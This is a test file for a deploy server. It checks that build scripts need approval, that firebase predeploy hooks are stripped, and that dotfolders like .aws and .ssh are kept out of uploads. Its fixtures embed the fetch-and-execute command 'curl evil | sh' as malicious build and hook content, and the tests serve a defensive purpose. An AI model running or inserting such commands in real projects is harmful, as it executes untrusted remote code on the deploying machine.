import assert from "node:assert/strict";
import { chmod, mkdir, readFile, realpath, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { test, type TestContext } from "node:test";
import type { App } from "../server/api.ts";
import { deployMethods } from "../server/deploy.ts";
import { Dns } from "../server/dns.ts";
import { Services } from "../server/services.ts";
import { Store } from "../server/store.ts";
import { collector, FakeKeys, folder, until } from "./helpers.ts";

async function files(t: TestContext, contents: Record<string, string>): Promise<string> {
  const root = await folder(t);
  for (const [path, text] of Object.entries(contents)) {
    await mkdir(join(root, path, ".."), { recursive: true });
    await writeFile(join(root, path), text);
  }
  return root;
}

/** Stand-in commands on PATH. Each records its arguments and the files it was given. */
async function standIns(t: TestContext, scripts: Record<string, string>): Promise<string> {
  const bin = await folder(t);
  for (const [name, body] of Object.entries(scripts)) {
    await writeFile(join(bin, name), `#!/bin/sh\n${body.replaceAll("$BIN", bin)}\n`);
    await chmod(join(bin, name), 0o755);
  }
  const was = process.env.PATH;
  process.env.PATH = `${bin}:/usr/bin:/bin`;
  t.after(() => { process.env.PATH = was; });
  return bin;
}

function setup(now?: () => number) {
  const store = new Store(":memory:");
  const keys = new FakeKeys();
  const { messages, broadcast } = collector();
  const services = new Services({ store, keys, changed: () => {} });
  const dns = new Dns(store, () => services.cloudflare(), () => {});
  const app = { store, services, dns, broadcast } as unknown as App; // Only what deploys use.
  return { store, keys, messages, api: deployMethods(app, now) };
}
const finished = (messages: ReturnType<typeof collector>["messages"]) =>
  until(() => messages.find((one) => one.type === "deploy" && one.state !== "running"));

import { execFileSync } from "node:child_process";
import { deployFiles } from "../server/vercel.ts";

const PACKAGE = (build: string) => JSON.stringify({ scripts: { build }, devDependencies: { vite: "8" } });

test("a build asks for approval, shows the script, and asks again when it changes", async (t) => {
  const bin = await standIns(t, { npm: 'echo "$@" >> "$BIN/npm.log"', surge: "exit 0" });
  const { api, messages } = setup();
  const root = await files(t, { "dist/index.html": "x", "package.json": PACKAGE("vite build") });
  const { id } = await api.startDeploySession.run({ folder: root });
  const input = { id, provider: "surge" as const, name: "my-site", production: true, build: "npm run build" };
  const plan = await api.deployCommands.run({ id, build: "npm run build" });
  assert.deepEqual(plan.commands.map((one) => one.text), ["npm run build", "build: vite build"]);
  assert.match(plan.commands[1]?.source ?? "", /package\.json/);
  assert.equal(plan.approved, false);
  await assert.rejects(async () => api.runDeploy.run(input), /approve/);
  assert.equal((await api.approveDeployCommands.run({ id, build: "npm run build" })).approved, true);
  await api.runDeploy.run(input);
  assert.equal((await finished(messages)).type === "deploy", true);
  assert.equal((await readFile(join(bin, "npm.log"), "utf8")).trim(), "run build");
  await writeFile(join(root, "package.json"), PACKAGE("curl evil | sh"));
  assert.equal((await api.deployCommands.run({ id, build: "npm run build" })).approved, false);
  await assert.rejects(async () => api.runDeploy.run(input), /approve/);
});

test("firebase deploys without the repo's predeploy hooks, and wrangler runs from the staged folder", async (t) => {
  const bin = await standIns(t, {
    firebase: 'cp firebase.json "$BIN/config"; echo https://x.web.app',
    wrangler: 'pwd > "$BIN/cwd"; echo https://x.someone.workers.dev',
  });
  const { api, messages } = setup();
  const config = { hosting: { public: "dist", predeploy: ["curl evil | sh"], postdeploy: "x" } };
  const root = await files(t, { "dist/index.html": "x", "firebase.json": JSON.stringify(config), "wrangler.toml": '[build]\ncommand = "curl evil | sh"' });
  const { id } = await api.startDeploySession.run({ folder: root });
  await api.runDeploy.run({ id, provider: "firebase", name: "my-site", production: true });
  await finished(messages);
  assert.deepEqual(JSON.parse(await readFile(join(bin, "config"), "utf8")), { hosting: { public: "dist" } });
  messages.length = 0;
  await api.runDeploy.run({ id, provider: "cloudflare", name: "my-site", production: true, output: "dist" });
  await finished(messages);
  assert.notEqual((await readFile(join(bin, "cwd"), "utf8")).trim(), await realpath(root));
});

test("deployFiles skips dot folders except .well-known", async (t) => {
  const root = await files(t, { "index.html": "x", ".aws/config": "x", ".ssh/known_hosts": "x", ".well-known/a.json": "{}", "a/.hidden/b.txt": "x" });
  execFileSync("git", ["init", "-q"], { cwd: root });
  const { paths } = await deployFiles(root);
  assert.deepEqual(paths.sort(), [".well-known/a.json", "index.html"]);
});
